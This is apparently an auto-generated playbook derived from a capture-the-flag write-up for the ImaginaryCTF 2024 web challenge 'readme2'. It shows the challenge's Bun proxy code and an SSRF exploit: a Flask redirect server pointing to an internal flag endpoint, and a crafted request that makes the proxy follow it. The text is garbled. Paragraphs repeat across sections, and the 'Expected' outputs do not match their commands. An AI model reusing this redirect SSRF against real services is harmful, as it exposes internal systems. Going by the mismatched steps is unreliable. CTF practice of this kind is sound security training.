# readme2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2B0E2494717D5CC8`
> Repository: siunam321/CTF-Writeups
> Original path: ImaginaryCTF-2024/Web/readme2/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/ImaginaryCTF-2024/Web/readme2/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** ImaginaryCTF 2024
**Difficulty:** 

## Description

Solved by: @siunam Contributor: @colonneil, @obeidat. 56 solves / 249 points Author: @maple3142 Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Concept

Solved by: @siunam Contributor: @colonneil, @obeidat. 56 solves / 249 points Author: @maple3142 Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for readme2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

python, file

## Phases

### enumeration: Enumeration

Index page: Hmm... It just respond us with Hello, World! in plaintext. Let's take a look at this web application by reviewing its source code! In this challenge, we can download a file: Turns out, this web application is really simple. In app.js, it uses Bun to serve 2 HTTP servers, where port 3000 is internal and port 4000 is external: Let's break it down! First off, what's our goal? Where's the flag? If we take a look at the port 3000 internal web server, if the request's path name starts with

```bash
┌[siunam♥Mercury]-(~/ctf/ImaginaryCTF-2024/Web/readme2)-[2024.07.23|13:21:19(HKT)]
└> file readme2.tar.gz
readme2.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 10240
┌[siunam♥Mercury]-(~/ctf/ImaginaryCTF-2024/Web/readme2)-[2024.07.23|13:21:21(HKT)]
└> tar xvzf readme2.tar.gz
app.js
Dockerfile
```

**Expected:** Bun.serve({
    async fetch(req) {
        if (req.url.includes('flag')) return new Response('Nope', { status: 403 })
        const headerContainsFlag = [...req.headers.entries()].some(([k, v]) => k.includes('flag') || v.includes('flag'))
        if (headerContainsFlag) return new Response('Nope', { status: 403 })
        [...]
    },
    port: 4000 // only this port are exposed to the public
})
...
Bun.serve({
    async fetch(req) {
        [...]
        const url = new URL(req.url)
        if (url.href.includes('flag')) return new Response('Nope', { status: 403 })
        [...]
    },
    port: 4000 // only this port are exposed to the public
})
...
Bun.serve({
    async fetch(req) {
        [...]
        return fetch(new URL(url.pathname + url.search, 'http://localhost:3000/'), {
            method: req.method,
            headers: req.headers,
            body: req.body
        })
    },
    port: 4000 // only this port are exposed to the public
})
...
HTTP/1.1 500 Internal Server Error

### enumeration: Enumeration (command 2)

Index page: Hmm... It just respond us with Hello, World! in plaintext. Let's take a look at this web application by reviewing its source code! In this challenge, we can download a file: Turns out, this web application is really simple. In app.js, it uses Bun to serve 2 HTTP servers, where port 3000 is internal and port 4000 is external: Let's break it down! First off, what's our goal? Where's the flag? If we take a look at the port 3000 internal web server, if the request's path name starts with

```javascript
const flag = process.env.FLAG || '<REDACTED_FLAG>'

Bun.serve({
    async fetch(req) {
        const url = new URL(req.url)
        if (url.pathname === '/') return new Response('Hello, World!')
        if (url.pathname.startsWith('/flag.txt')) return new Response(flag)
        return new Response(`404 Not Found: ${url.pathname}`, { status: 404 })
    },
    port: 3000
})
Bun.serve({
    async fetch(req) {
        if (req.url.includes('flag')) return new Response('Nope', { status: 403 })
        const headerContainsFlag = [...req.headers.entries()].some(([k, v]) => k.includes('flag') || v.includes('flag'))
        if (headerContainsFlag) return new Response('Nope', { status: 403 })
        const url = new URL(req.url)
        if (url.href.includes('flag')) return new Response('Nope', { status: 403 })
        return fetch(new URL(url.pathname + url.search, 'http://localhost:3000/'), {
            method: req.method,
            headers: req.headers,
            body: req.body
        })
    },
    port: 4000 // only this port are exposed to the public
})
```

**Expected:** Bun.serve({
    async fetch(req) {
        if (req.url.includes('flag')) return new Response('Nope', { status: 403 })
        const headerContainsFlag = [...req.headers.entries()].some(([k, v]) => k.includes('flag') || v.includes('flag'))
        if (headerContainsFlag) return new Response('Nope', { status: 403 })
        [...]
    },
    port: 4000 // only this port are exposed to the public
})
...
Bun.serve({
    async fetch(req) {
        [...]
        const url = new URL(req.url)
        if (url.href.includes('flag')) return new Response('Nope', { status: 403 })
        [...]
    },
    port: 4000 // only this port are exposed to the public
})
...
Bun.serve({
    async fetch(req) {
        [...]
        return fetch(new URL(url.pathname + url.search, 'http://localhost:3000/'), {
            method: req.method,
            headers: req.headers,
            body: req.body
        })
    },
    port: 4000 // only this port are exposed to the public
})
...
HTTP/1.1 500 Internal Server Error

### enumeration: Enumeration (command 3)

Index page: Hmm... It just respond us with Hello, World! in plaintext. Let's take a look at this web application by reviewing its source code! In this challenge, we can download a file: Turns out, this web application is really simple. In app.js, it uses Bun to serve 2 HTTP servers, where port 3000 is internal and port 4000 is external: Let's break it down! First off, what's our goal? Where's the flag? If we take a look at the port 3000 internal web server, if the request's path name starts with

```javascript
const flag = process.env.FLAG || '<REDACTED_FLAG>'

Bun.serve({
    async fetch(req) {
        const url = new URL(req.url)
        if (url.pathname === '/') return new Response('Hello, World!')
        if (url.pathname.startsWith('/flag.txt')) return new Response(flag)
        return new Response(`404 Not Found: ${url.pathname}`, { status: 404 })
    },
    port: 3000
})
```

**Expected:** Bun.serve({
    async fetch(req) {
        if (req.url.includes('flag')) return new Response('Nope', { status: 403 })
        const headerContainsFlag = [...req.headers.entries()].some(([k, v]) => k.includes('flag') || v.includes('flag'))
        if (headerContainsFlag) return new Response('Nope', { status: 403 })
        [...]
    },
    port: 4000 // only this port are exposed to the public
})
...
Bun.serve({
    async fetch(req) {
        [...]
        const url = new URL(req.url)
        if (url.href.includes('flag')) return new Response('Nope', { status: 403 })
        [...]
    },
    port: 4000 // only this port are exposed to the public
})
...
Bun.serve({
    async fetch(req) {
        [...]
        return fetch(new URL(url.pathname + url.search, 'http://localhost:3000/'), {
            method: req.method,
            headers: req.headers,
            body: req.body
        })
    },
    port: 4000 // only this port are exposed to the public
})
...
HTTP/1.1 500 Internal Server Error

### exploitation: Exploitation

With the above information, we can host a web application that redirects a request to http://localhost:3000/flag.txt! Note: The localhost:3000 is because we want to redirect the fetch request to the internal web server. To do so, we can write a simple Python Flask web application: Then, send the following request to the external web server: Flag: <REDACTED_FLAG>

```python
#!/usr/bin/env python3
from flask import Flask, redirect

app = Flask(__name__)

@app.route('/redirect')
def redirectRequest():
    return redirect('http://localhost:3000/flag.txt')

if __name__ == '__main__':
    app.run('0.0.0.0', port=8000, debug=True)
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/ImaginaryCTF-2024/Web/readme2)-[2024.07.23|13:55:40(HKT)]
└> python3 solve.py
 * Serving Flask app 'solve'
 * Debug mode: on
WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead.
 * Running on all addresses (0.0.0.0)
 * Running on http://127.0.0.1:8000
 * Running on http://{target_ip}:8000
[...]

### exploitation: Exploitation (command 2)

With the above information, we can host a web application that redirects a request to http://localhost:3000/flag.txt! Note: The localhost:3000 is because we want to redirect the fetch request to the internal web server. To do so, we can write a simple Python Flask web application: Then, send the following request to the external web server: Flag: <REDACTED_FLAG>

Documented artifact:
GET //{target_ip}:8000/redirect HTTP/1.1

**Expected:** ┌[siunam♥Mercury]-(~/ctf/ImaginaryCTF-2024/Web/readme2)-[2024.07.23|13:55:40(HKT)]
└> python3 solve.py
 * Serving Flask app 'solve'
 * Debug mode: on
WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead.
 * Running on all addresses (0.0.0.0)
 * Running on http://127.0.0.1:8000
 * Running on http://{target_ip}:8000
[...]

### exploitation: Exploitation (command 3)

With the above information, we can host a web application that redirects a request to http://localhost:3000/flag.txt! Note: The localhost:3000 is because we want to redirect the fetch request to the internal web server. To do so, we can write a simple Python Flask web application: Then, send the following request to the external web server: Flag: <REDACTED_FLAG>

```bash
{target_ip} - - [23/Jul/2024 13:56:42] "GET /redirect HTTP/1.1" 302 -
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/ImaginaryCTF-2024/Web/readme2)-[2024.07.23|13:55:40(HKT)]
└> python3 solve.py
 * Serving Flask app 'solve'
 * Debug mode: on
WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead.
 * Running on all addresses (0.0.0.0)
 * Running on http://127.0.0.1:8000
 * Running on http://{target_ip}:8000
[...]

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `ImaginaryCTF-2024/Web/readme2/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/ImaginaryCTF-2024/Web/readme2/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
